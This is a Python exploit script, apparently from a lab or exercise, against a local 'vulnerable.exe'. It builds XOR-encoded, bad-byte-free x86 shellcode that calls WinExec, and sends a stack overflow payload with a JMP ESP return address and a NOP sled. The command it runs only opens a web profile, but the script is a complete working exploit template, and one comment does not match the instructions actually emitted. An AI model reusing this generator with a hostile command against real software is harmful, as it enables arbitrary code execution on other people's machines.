import subprocess
import struct

target   = "vulnerable.exe"
offset   = 517
jmp_esp  = b"\xFD\x99\x62\x76"
WINEXEC  = 0x760348F0

cmd = b"cmd /c start https://codeforces.com/profile/Ahmad-Skeptical"

# Pad cmd to a multiple of 4 bytes (stack pushes are 4-byte aligned)
pad        = (4 - len(cmd) % 4) % 4
cmd_padded = cmd + b"\x00" * pad

# Split into 4-byte chunks and reverse (stack grows downward)
chunks = [cmd_padded[i:i+4] for i in range(0, len(cmd_padded), 4)]
chunks.reverse()

push_instructions = b""

for chunk in chunks:
    has_null = 0x00 in chunk
    has_bad  = 0x0a in chunk

    if not has_null and not has_bad:
        # Clean chunk — direct PUSH imm32
        push_instructions += b"\x68" + chunk

    elif chunk == bytes(4):
        # All-zero chunk — use XOR EAX, EAX; PUSH EAX
        push_instructions += b"\x31\xc0\x50"

    else:
        # Chunk contains bad bytes — XOR encode with a safe key
        for key in range(1, 256):
            if key == 0x0a:
                continue
            enc = bytes([b ^ key for b in chunk])
            if 0x00 not in enc and 0x0a not in enc:
                break

        # Broadcast key to a full DWORD: key | key<<8 | key<<16 | key<<24
        key_dword  = key | (key << 8) | (key << 16) | (key << 24)
        key_packed = struct.pack("<I", key_dword)

        if 0x00 in key_packed or 0x0a in key_packed:
            # Key DWORD itself has bad bytes — load via XOR EAX, EAX then MOV AL
            push_instructions += b"\x31\xc0"
            push_instructions += b"\xb8" + bytes([b ^ key for b in chunk])
            push_instructions += b"\x34" + bytes([key])
            push_instructions += b"\x50"
        else:
            # Key DWORD is clean — MOV EBX, encoded; XOR EBX, key_dword; PUSH EBX
            push_instructions += b"\xbb" + bytes([b ^ key for b in chunk])
            push_instructions += b"\x35" + key_packed
            push_instructions += b"\x50"

# Build shellcode:
#   push_instructions  — places cmd string on stack
#   mov ecx, esp       — ECX = pointer to cmd string
#   mov edx, 1         — uCmdShow = SW_SHOW
#   xor edx, edx       \
#   inc edx            / (avoids null byte from mov edx, 1)
#   push ecx           — arg2: uCmdShow (actually push ecx first as lpCmdLine)
#   mov eax, WINEXEC   — load WinExec address
#   call eax           — WinExec(cmd, 1)
shellcode  = b""
shellcode += push_instructions
shellcode += b"\x89\xe1"                       # mov ecx, esp
shellcode += b"\x6a\x01"                       # push 1  (uCmdShow)
shellcode += b"\x51"                           # push ecx (lpCmdLine)
shellcode += b"\xb8" + struct.pack("<I", WINEXEC)  # mov eax, WINEXEC
shellcode += b"\xff\xd0"                       # call eax

# Verify shellcode is free of bad bytes before building payload
bad = [i for i, b in enumerate(shellcode) if b in (0x00, 0x0a)]
if bad:
    print(f"[!] Bad bytes at: {bad}")
    for i in bad:
        print(f"    [{i}] = 0x{shellcode[i]:02X}  context: {shellcode[max(0,i-2):i+3].hex(' ')}")
else:
    print(f"[+] Shellcode clean! {len(shellcode)} bytes — no 0x00 or 0x0A")

# Final payload: padding + JMP ESP + NOP sled + shellcode + newline terminator
payload = b"A" * offset + jmp_esp + b"\x90" * 32 + shellcode + b"\n"

print(f"[+] Command   : {cmd.decode()}")
print(f"[+] Shellcode : {len(shellcode)} bytes")
print(f"[+] Total     : {len(payload)} bytes")
print("[+] Launching exploit...")

p = subprocess.Popen([target], stdin=subprocess.PIPE)
p.communicate(input=payload)